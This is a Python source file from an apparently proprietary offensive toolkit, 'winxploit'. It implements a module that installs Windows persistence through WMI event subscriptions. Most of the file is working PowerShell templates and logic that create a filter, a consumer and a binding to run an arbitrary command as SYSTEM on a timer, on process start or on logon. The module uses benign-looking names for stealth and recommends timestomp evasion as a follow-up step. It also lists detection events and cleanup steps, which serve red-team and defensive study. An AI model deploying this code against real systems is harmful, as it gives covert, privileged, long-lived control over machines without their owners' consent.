"""
winxploit.modules.persistence.wmi_event - WMI Event Subscription Persistence
==============================================================================

Establishes persistence by creating a WMI event subscription consisting of
three objects:

    1. ``__EventFilter`` -- defines the trigger condition (timer, process
       start, or user logon).
    2. ``CommandLineEventConsumer`` -- defines the action (command execution).
    3. ``__FilterToConsumerBinding`` -- links filter to consumer.

WMI event subscriptions persist in the CIM repository
(``C:\\Windows\\System32\\wbem\\Repository``) and survive reboots.

**Mechanism**: The WMI service (``winmgmt``) evaluates active event filters
on an ongoing basis.  When the trigger fires, the bound consumer executes
the specified command under ``NT AUTHORITY\\SYSTEM``.

OPSEC considerations:
    - **MEDIUM**: WMI event subscriptions are less commonly inspected than
      registry Run keys or scheduled tasks.  However, EDR products
      increasingly monitor WMI object creation (Sysmon Event ID 19, 20, 21).
    - The subscription is stored in the CIM repository on disk, which can be
      parsed forensically.

Detection surface:
    - Sysmon Event ID 19 (WmiEventFilter activity detected)
    - Sysmon Event ID 20 (WmiEventConsumer activity detected)
    - Sysmon Event ID 21 (WmiEventConsumerToFilter activity detected)
    - CIM repository on disk (``C:\\Windows\\System32\\wbem\\Repository``)
    - Process creation when subscription fires (Sysmon Event ID 1)

Prerequisites:
    - Local Administrator access (required to create permanent WMI event
      subscriptions).

MITRE ATT&CK: T1546.003 (Event Triggered Execution: WMI Event Subscription)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import uuid
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# WQL templates for event filters
# ---------------------------------------------------------------------------

_TIMER_WQL = (
    "SELECT * FROM __TimerEvent "
    "WHERE TimerID = '{timer_id}'"
)

_PROCESS_START_WQL = (
    "SELECT * FROM __InstanceCreationEvent WITHIN 10 "
    "WHERE TargetInstance ISA 'Win32_Process'"
)

_LOGON_WQL = (
    "SELECT * FROM __InstanceCreationEvent WITHIN 15 "
    "WHERE TargetInstance ISA 'Win32_LogonSession' "
    "AND TargetInstance.LogonType = 2"
)

# PowerShell templates for WMI subscription creation
_PS_CREATE_FILTER = (
    "$ns = 'root/subscription'; "
    "$filter = Set-WmiInstance -Namespace $ns "
    "-Class __EventFilter "
    "-Arguments @{{ "
    "Name='{name}'; "
    "EventNamespace='root/cimv2'; "
    "QueryLanguage='WQL'; "
    "Query=\"{query}\" "
    "}}; "
    "Write-Output ('FILTER_CREATED:' + $filter.Name)"
)

_PS_CREATE_CONSUMER = (
    "$ns = 'root/subscription'; "
    "$consumer = Set-WmiInstance -Namespace $ns "
    "-Class CommandLineEventConsumer "
    "-Arguments @{{ "
    "Name='{name}'; "
    "CommandLineTemplate='{command}' "
    "}}; "
    "Write-Output ('CONSUMER_CREATED:' + $consumer.Name)"
)

_PS_CREATE_BINDING = (
    "$ns = 'root/subscription'; "
    "$filter = Get-WmiObject -Namespace $ns "
    "-Class __EventFilter -Filter \"Name='{name}'\"; "
    "$consumer = Get-WmiObject -Namespace $ns "
    "-Class CommandLineEventConsumer -Filter \"Name='{name}'\"; "
    "if ($filter -and $consumer) {{ "
    "$binding = Set-WmiInstance -Namespace $ns "
    "-Class __FilterToConsumerBinding "
    "-Arguments @{{ "
    "Filter=$filter; "
    "Consumer=$consumer "
    "}}; "
    "Write-Output 'BINDING_CREATED' "
    "}} else {{ Write-Output 'BINDING_FAILED_MISSING_OBJECTS' }}"
)

_PS_CREATE_TIMER = (
    "$timer = Set-WmiInstance -Namespace 'root/cimv2' "
    "-Class __IntervalTimerInstruction "
    "-Arguments @{{ "
    "TimerID='{timer_id}'; "
    "IntervalBetweenEvents={interval_ms} "
    "}}; "
    "Write-Output ('TIMER_CREATED:' + $timer.TimerID)"
)

# PowerShell templates for cleanup
_PS_CLEANUP_FILTER = (
    "Get-WmiObject -Namespace 'root/subscription' "
    "-Class __EventFilter -Filter \"Name='{name}'\" | "
    "Remove-WmiObject"
)

_PS_CLEANUP_CONSUMER = (
    "Get-WmiObject -Namespace 'root/subscription' "
    "-Class CommandLineEventConsumer -Filter \"Name='{name}'\" | "
    "Remove-WmiObject"
)

_PS_CLEANUP_BINDING = (
    "$f = Get-WmiObject -Namespace 'root/subscription' "
    "-Class __EventFilter -Filter \"Name='{name}'\"; "
    "Get-WmiObject -Namespace 'root/subscription' "
    "-Class __FilterToConsumerBinding | "
    "Where-Object {{ $_.Filter -match '{name}' }} | "
    "Remove-WmiObject"
)

_PS_CLEANUP_TIMER = (
    "Get-WmiObject -Namespace 'root/cimv2' "
    "-Class __IntervalTimerInstruction -Filter \"TimerID='{timer_id}'\" | "
    "Remove-WmiObject"
)


class WMIEventPersistence(BaseModule):
    """Establish persistence via WMI event subscription.

    Creates a permanent WMI event subscription (filter + consumer + binding)
    that executes a command when the configured trigger fires.  Supported
    triggers:

    - **timer**: fires at a regular interval (configurable in seconds).
      Uses ``__IntervalTimerInstruction`` with ``IntervalBetweenEvents``
      specified in milliseconds.
    - **process_start**: fires whenever a new Win32_Process is created.
    - **logon**: fires on interactive user logon (LogonType 2).

    Features:
        - Randomized filter/consumer names for stealth (optional).
        - Race condition prevention: validates filter and consumer exist
          before creating the binding.
        - Input sanitization via ``sanitize_command_arg``.
        - Timer interval validation (minimum 60 seconds to prevent
          excessive firing).

    Workflow:
        1. Verify Administrator privileges and WMI service availability.
        2. Sanitize command input.
        3. Clean up any pre-existing subscription with the same name.
        4. Create the __EventFilter with the appropriate WQL query.
        5. Create the CommandLineEventConsumer with the payload command.
        6. Create the __FilterToConsumerBinding (with existence checks).
        7. If using a timer trigger, create an __IntervalTimerInstruction.
        8. Verify the subscription with Get-WmiObject queries.
        9. Record all WMI artifacts.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/wmi_event"
    description = (
        "Persistent WMI event subscription (filter + consumer + binding) "
        "that triggers command execution on timer, process start, or logon"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1546/003/",
        "https://docs.microsoft.com/en-us/windows/win32/wmisdk/receiving-a-wmi-event",
        "https://www.fireeye.com/blog/threat-research/2016/08/wmi_vs_wmi_monit.html",
    ]
    mitre_attack = ["T1546.003"]
    target_os = ["Windows"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "WMI EventFilter creation (Sysmon Event ID 19)",
        "WMI EventConsumer creation (Sysmon Event ID 20)",
        "WMI FilterToConsumerBinding (Sysmon Event ID 21)",
        "CIM repository modification on disk",
        "Process creation when subscription fires (Sysmon Event ID 1)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _subscription_created: bool
    _event_name: str
    _timer_trigger: bool
    _timer_id: str

    def __init__(self) -> None:
        self._subscription_created = False
        self._event_name = ""
        self._timer_trigger = False
        self._timer_id = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="EVENT_NAME",
            description=(
                "Name for the WMI event filter and consumer "
                "(set to 'auto' for randomized name)"
            ),
            option_type=OptionType.STRING,
            required=True,
            default="WindowsCoreUpdateCheck",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute when the event fires",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TRIGGER_TYPE",
            description="Type of event trigger",
            option_type=OptionType.ENUM,
            required=True,
            default="timer",
            choices=["timer", "process_start", "logon"],
        )
        self.register_option(
            name="TIMER_INTERVAL",
            description=(
                "Timer interval in seconds (used with 'timer' trigger, "
                "minimum 60s)"
            ),
            option_type=OptionType.INTEGER,
            required=False,
            default=3600,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for WMI event subscription persistence.

        Validates:
            1. Windows OS.
            2. WMI service is running.
            3. Administrator privileges.
            4. Event name not already in use.
        """
        event_name = self._resolve_event_name()

        try:
            # OS check
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            # WMI service check
            stdout, _, rc = await self._exec(
                session, 'sc query winmgmt 2>nul'
            )
            if rc != 0 or "RUNNING" not in stdout.upper():
                return CheckResult.not_vulnerable(
                    details="WMI service (winmgmt) is not running"
                )

            # Admin check
            is_admin = await self._is_admin(session)
            if not is_admin:
                return CheckResult.not_vulnerable(
                    details=(
                        "Permanent WMI event subscriptions require "
                        "Administrator privileges"
                    )
                )

            # Check for existing subscription
            ps_check = (
                f"powershell.exe -NoProfile -Command \""
                f"$f = Get-WmiObject -Namespace 'root/subscription' "
                f"-Class __EventFilter -Filter \\\"Name='{event_name}'\\\" "
                f"-ErrorAction SilentlyContinue; "
                f"if ($f) {{ Write-Output 'EXISTS' }} "
                f"else {{ Write-Output 'FREE' }}\""
            )
            stdout, _, rc = await self._exec(session, ps_check)
            if "EXISTS" in stdout.upper():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"WMI event filter '{event_name}' already exists -- "
                        "will be replaced"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    "WMI event subscription persistence available -- "
                    f"winmgmt running, admin confirmed, name '{event_name}' free"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Create the WMI event subscription for persistence.

        Steps:
            1. Verify privileges and WMI service.
            2. Sanitize command input.
            3. Clean up any pre-existing subscription.
            4. Create __EventFilter.
            5. Create CommandLineEventConsumer.
            6. Verify filter/consumer existence before binding (race prevention).
            7. Create __FilterToConsumerBinding.
            8. Create __IntervalTimerInstruction if using timer trigger.
            9. Verify the subscription.
            10. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- WMI Event Subscription")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        event_name = self._resolve_event_name()
        command = self.get_option("COMMAND")
        trigger_type = str(self.get_option("TRIGGER_TYPE")).lower()
        timer_interval = self.get_option("TIMER_INTERVAL") or 3600

        # Sanitize command input
        try:
            command = sanitize_command_arg(command)
            event_name = sanitize_command_arg(event_name)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        # Validate timer interval (minimum 60 seconds)
        if trigger_type == "timer" and timer_interval < 60:
            output_lines.append(
                f"[!] Timer interval {timer_interval}s is below minimum (60s), "
                "clamping to 60s"
            )
            timer_interval = 60

        self._event_name = event_name
        timer_id = f"{event_name}_Timer"
        self._timer_id = timer_id

        output_lines.append(f"[*] Event name    : {event_name}")
        output_lines.append(f"[*] Trigger type  : {trigger_type}")
        output_lines.append(f"[*] Command       : {command}")
        if trigger_type == "timer":
            interval_ms = timer_interval * 1000
            output_lines.append(
                f"[*] Timer interval: {timer_interval}s ({interval_ms}ms)"
            )
        output_lines.append("")

        try:
            # Admin check
            output_lines.append("[*] Verifying Administrator privileges ...")
            is_admin = await self._is_admin(session)
            if not is_admin:
                return ModuleResult.failure(
                    error="WMI event subscriptions require Administrator privileges",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Administrator privileges confirmed")
            output_lines.append("")

            # Resolve WQL query
            if trigger_type == "timer":
                wql = _TIMER_WQL.format(timer_id=timer_id)
            elif trigger_type == "process_start":
                wql = _PROCESS_START_WQL
            elif trigger_type == "logon":
                wql = _LOGON_WQL
            else:
                return ModuleResult.failure(
                    error=f"Unknown trigger type: {trigger_type}",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[*] WQL query: {wql}")
            output_lines.append("")

            # Clean up any existing subscription with the same name
            output_lines.append("[*] Removing any pre-existing subscription ...")
            await self._cleanup_subscription(session, event_name, timer_id)
            output_lines.append("[+] Pre-existing subscription cleared")
            output_lines.append("")

            # Step 1: Create EventFilter
            output_lines.append("[*] Creating __EventFilter ...")
            ps_filter = _PS_CREATE_FILTER.format(
                name=event_name, query=wql.replace('"', '\\"')
            )
            stdout, stderr, rc = await self._run_ps(session, ps_filter)
            if "FILTER_CREATED" not in stdout:
                error_detail = stderr.strip() or stdout.strip()
                return ModuleResult.failure(
                    error=f"Failed to create EventFilter: {error_detail}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] EventFilter '{event_name}' created")

            # Step 2: Create CommandLineEventConsumer
            output_lines.append("[*] Creating CommandLineEventConsumer ...")
            escaped_command = command.replace("'", "''")
            ps_consumer = _PS_CREATE_CONSUMER.format(
                name=event_name, command=escaped_command
            )
            stdout, stderr, rc = await self._run_ps(session, ps_consumer)
            if "CONSUMER_CREATED" not in stdout:
                error_detail = stderr.strip() or stdout.strip()
                return ModuleResult.failure(
                    error=f"Failed to create EventConsumer: {error_detail}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] CommandLineEventConsumer '{event_name}' created")

            # Step 3: Create FilterToConsumerBinding
            # The binding template includes existence checks for both filter
            # and consumer to prevent race conditions
            output_lines.append("[*] Creating __FilterToConsumerBinding ...")
            ps_binding = _PS_CREATE_BINDING.format(name=event_name)
            stdout, stderr, rc = await self._run_ps(session, ps_binding)
            if "BINDING_FAILED_MISSING_OBJECTS" in stdout:
                return ModuleResult.failure(
                    error=(
                        "Binding failed: filter or consumer missing -- "
                        "possible race condition"
                    ),
                    output="\n".join(output_lines),
                )
            if "BINDING_CREATED" not in stdout:
                error_detail = stderr.strip() or stdout.strip()
                return ModuleResult.failure(
                    error=f"Failed to create binding: {error_detail}",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] FilterToConsumerBinding created")

            self._subscription_created = True

            # Step 4: Create timer instruction if needed
            if trigger_type == "timer":
                output_lines.append("[*] Creating __IntervalTimerInstruction ...")
                interval_ms = timer_interval * 1000
                ps_timer = _PS_CREATE_TIMER.format(
                    timer_id=timer_id, interval_ms=interval_ms
                )
                stdout, stderr, rc = await self._run_ps(session, ps_timer)
                if "TIMER_CREATED" not in stdout:
                    output_lines.append(
                        "[!] Timer creation may have failed -- "
                        "subscription still active but timer may not fire"
                    )
                else:
                    output_lines.append(
                        f"[+] Timer '{timer_id}' created "
                        f"(interval: {timer_interval}s = {interval_ms}ms)"
                    )
                self._timer_trigger = True
            output_lines.append("")

            # Record artifacts
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.WMI_SUBSCRIPTION,
                    path=f"root/subscription:__EventFilter.Name='{event_name}'",
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f"powershell.exe -NoProfile -Command \""
                        f"Get-WmiObject -Namespace 'root/subscription' "
                        f"-Class __EventFilter -Filter \\\"Name='{event_name}'\\\" | "
                        f"Remove-WmiObject\""
                    ),
                    description=f"WMI EventFilter: {event_name}",
                )
            )
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.WMI_SUBSCRIPTION,
                    path=f"root/subscription:CommandLineEventConsumer.Name='{event_name}'",
                    action=ArtifactAction.CREATED,
                    description=f"WMI CommandLineEventConsumer: {event_name}",
                )
            )
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.WMI_SUBSCRIPTION,
                    path=f"root/subscription:__FilterToConsumerBinding({event_name})",
                    action=ArtifactAction.CREATED,
                    description=f"WMI FilterToConsumerBinding for {event_name}",
                )
            )

            # Verify
            output_lines.append("[*] Verifying subscription ...")
            verified = await self._verify_subscription(session, event_name)
            if verified:
                output_lines.append("[+] WMI event subscription verified")
            else:
                output_lines.append(
                    "[!] Could not verify subscription (may still be active)"
                )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Event name   : {event_name}")
            output_lines.append(f"    Trigger      : {trigger_type}")
            output_lines.append(f"    Command      : {command}")
            output_lines.append("    Context      : NT AUTHORITY\\SYSTEM")
            output_lines.append("    Repository   : C:\\Windows\\System32\\wbem\\Repository")
            output_lines.append("")
            output_lines.append("[*] Detection surface:")
            output_lines.append("    - Sysmon Event ID 19 (WMI EventFilter activity)")
            output_lines.append("    - Sysmon Event ID 20 (WMI EventConsumer activity)")
            output_lines.append("    - Sysmon Event ID 21 (WMI Binding activity)")
            output_lines.append("    - CIM repository on disk (forensic analysis)")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"WMI event subscription persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "wmi_event_subscription",
                "event_name": event_name,
                "trigger_type": trigger_type,
                "wql_query": wql,
                "command": command,
                "timer_interval_seconds": timer_interval if trigger_type == "timer" else None,
                "timer_interval_ms": timer_interval * 1000 if trigger_type == "timer" else None,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1546.003"],
            next_recommended=[
                "persistence/com_hijack",
                "persistence/registry_run",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the WMI event subscription to undo persistence.

        Deletes the filter, consumer, binding, and timer objects.
        Returns ``True`` if all components were successfully removed.
        """
        if not self._subscription_created or not self._event_name:
            return True

        try:
            success = await self._cleanup_subscription(
                session, self._event_name, self._timer_id
            )
            if success:
                self._subscription_created = False
            return success
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    def _resolve_event_name(self) -> str:
        """Resolve event name, generating a randomized name if 'auto'."""
        raw_name = self.get_option("EVENT_NAME")
        if raw_name and str(raw_name).lower() == "auto":
            suffix = uuid.uuid4().hex[:8].upper()
            return f"WinSvcHealth_{suffix}"
        return raw_name

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _run_ps(
        self, session: Any, ps_script: str
    ) -> tuple[str, str, int]:
        """Execute a PowerShell script and return (stdout, stderr, rc)."""
        escaped = ps_script.replace('"', '\\"')
        cmd = f'powershell.exe -NoProfile -Command "{escaped}"'
        return await self._exec(session, cmd)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()

    async def _verify_subscription(
        self, session: Any, event_name: str
    ) -> bool:
        """Verify that the WMI event subscription exists."""
        ps_cmd = (
            f"$f = Get-WmiObject -Namespace 'root/subscription' "
            f"-Class __EventFilter -Filter \"Name='{event_name}'\" "
            f"-ErrorAction SilentlyContinue; "
            f"$c = Get-WmiObject -Namespace 'root/subscription' "
            f"-Class CommandLineEventConsumer -Filter \"Name='{event_name}'\" "
            f"-ErrorAction SilentlyContinue; "
            f"if ($f -and $c) {{ Write-Output 'VERIFIED' }} "
            f"else {{ Write-Output 'MISSING' }}"
        )
        stdout, _, rc = await self._run_ps(session, ps_cmd)
        return "VERIFIED" in stdout

    async def _cleanup_subscription(
        self, session: Any, event_name: str, timer_id: str
    ) -> bool:
        """Remove all WMI event subscription components."""
        # Remove binding first (depends on filter + consumer)
        ps = _PS_CLEANUP_BINDING.format(name=event_name)
        await self._run_ps(session, ps)

        # Remove consumer
        ps = _PS_CLEANUP_CONSUMER.format(name=event_name)
        await self._run_ps(session, ps)

        # Remove filter
        ps = _PS_CLEANUP_FILTER.format(name=event_name)
        await self._run_ps(session, ps)

        # Remove timer if applicable
        if self._timer_trigger and timer_id:
            ps = _PS_CLEANUP_TIMER.format(timer_id=timer_id)
            await self._run_ps(session, ps)

        # Verify cleanup
        verified = await self._verify_subscription(session, event_name)
        return not verified
